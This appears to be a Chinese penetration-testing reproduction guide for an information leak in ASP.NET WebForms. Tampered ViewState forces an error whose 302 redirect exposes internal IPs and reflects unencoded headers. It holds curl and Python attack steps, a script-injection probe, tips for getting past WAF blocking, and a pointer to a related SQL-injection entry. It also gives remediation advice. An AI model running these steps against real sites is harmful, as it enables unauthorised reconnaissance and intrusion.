# ASP.NET WebForms 全局异常页 302 Location 请求上下文泄露（复现手册）

## 0. 识别
- 站点为 ASP.NET WebForms：任意 .aspx 页含 `__VIEWSTATE` / `__VIEWSTATEGENERATOR` / `__EVENTVALIDATION`。
- 响应头常带 `X-Powered-By: ASP.NET`、`X-AspNet-Version`。
- 异常后返回 **302** 而非 500 → 说明 Global.asax 里 `Application_Error` 做了 `Response.Redirect("/DefaultError.aspx?m=" + ...)`。
- 典型场景：电子签章 / eSign 类 .NET 门户（登录页即 `/Index.aspx`）。

## 1. 原理
`Application_Error` 把 `Server.GetLastError().Message` 与自拼的请求上下文（Client IP、Port、Referer、Path、User-Agent、ViewState）urlencode 后拼进 `Location`。
- Client IP 是**服务器视角**看到的源地址（NAT/内网侧），常为 RFC1918 → 泄露内网网段。
- Referer / User-Agent 完全由客户端控制，且未做 HTML/JS 编码 → 可信域名下的任意文本反射。
- 整个链路不校验身份，未认证可打。

## 2. 复现步骤

### 2.1 取表单状态
```bash
BASE=https://<HOST>
curl -sS --noproxy '*' -c cj.txt -D h1.txt -o page.html "$BASE/Index.aspx"
grep -o 'name="__VIEWSTATE"[^>]*value="[^"]*"' page.html | head -1
```

### 2.2 篡改 ViewState 尾字节
```python
import re, base64
html = open('page.html', encoding='utf-8', errors='replace').read()
def hv(n):
    m = re.search(r'name="%s"[^>]*value="([^"]*)"' % n, html)
    return m.group(1) if m else ''
vs, vg, ev = hv('__VIEWSTATE'), hv('__VIEWSTATEGENERATOR'), hv('__EVENTVALIDATION')
raw = bytearray(base64.b64decode(vs))
raw[-1] ^= 0x01                       # 只翻最后一个字节，避免破坏长度/结构
open('body.txt', 'w').write(
    '__EVENTTARGET=&__EVENTARGUMENT=&__VIEWSTATE=%s&__VIEWSTATEGENERATOR=%s&__EVENTVALIDATION=%s'
    '&ctl00$MainContent$txtUsuario=zz&ctl00$MainContent$txtPassword=x&ctl00$MainContent$btnLogin=Ingresar'
    % (base64.b64encode(bytes(raw)).decode(), vg, ev))
```

### 2.3 发包 + 反射探针
```bash
curl -sS --noproxy '*' -b cj.txt -o /dev/null -D - \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'User-Agent: <script>alert(1)</script>' \
  -H 'Referer: https://<HOST>/probe' \
  --data-binary @body.txt "$BASE/Index.aspx"
```

### 2.4 读结果
```
HTTP/1.1 302 Found
Location: /DefaultError.aspx?m=Validation of viewstate MAC failed. If this application is hosted
  by a Web Farm or cluster, ensure that <machineKey> configuration specifies the same validationKey
  and validation algorithm. AutoGenerate cannot be used in a cluster. Invalid viewstate.
  %09Client IP: 10.x.x.x%09Port: <port>%09Referer: <原样>%09Path: /Index.aspx%09User-Agent: <原样>%09ViewState: <base64>
```
`%09` 即 Tab，是上下文各字段的分隔符（可当稳定判据）。

## 3. 判据
| 现象 | 结论 |
|---|---|
| Location 含 `Client IP:` + `Port:` + `Path:` | 请求上下文泄露成立 |
| Client IP 为 10/172.16-31/192.168 段 | 内网拓扑泄露 |
| UA 段的 `<script>alert(1)</script>` 原样出现 | 未编码反射成立 |
| Location 含 `Validation of viewstate MAC failed` | 目标启用了 ViewState MAC |
| 302 无 `m=` | 未命中该机制 |

## 4. 阴性/边界（不要升级成误报）
- `X-Forwarded-For: 127.0.0.1` / `<script>` 均不改变 Client IP → 取 socket 源地址，不信任头。
- Referer 中 `%0d%0a` 保持字面、不被二次解码 → **无响应拆分 / header 注入**。
- `GET /DefaultError.aspx?m=<任意>` 一律 302 回 `/Index.aspx`，`m` 不渲染 → **无反射型 XSS**。
- 表单字段提交 `<script>` 被 ASP.NET request validation 拦截（302），落页时 HTML 实体编码。
- `m=zz'` 无 SQL 错误 → 该参数不落库，**无 SQLi**。

## 5. 失败时的常见原因
1. 页面无 `__VIEWSTATE`：非 WebForms，换触发点（畸形参数 / 超长 URL / 非法 Content-Type / 畸形 Content-Length）。
2. `enableViewStateMac="false"`：篡改不报 MAC 错，须换一个必然抛异常的业务输入。
3. `customErrors="On"` 且异常由 framework 直接处理、不经过 `Application_Error`：只回通用错误页。
4. 前置 WAF/F5 ASM 把 POST 拦成 403：降速（≥2s）、换 GET 型异常、或直接构造会失败的其他请求。
5. 本机跑 fake-ip 型代理（Clash 等）：不加 `--noproxy '*'` 会得到 127.x / TLS EOF 的假结果。

## 6. 处置建议（给防守方）
- `Application_Error` 只写日志，不把 `e.Message` / 请求上下文放进 URL。
- 错误跳转固定到静态页，不带任何查询参数。
- 需要定位信息时用服务端请求 ID，客户端凭 ID 查日志。

## 7. 关联
同一站点的另一独立入口（登录用户名 → 访问日志 INSERT 的 SQL 注入）见
`aspnet-webforms-login-username-preauth-sqli-loginsert`。两者共享 GET /Index.aspx 取 VIEWSTATE 的前置，
但利用点与效果不同，请勿合并。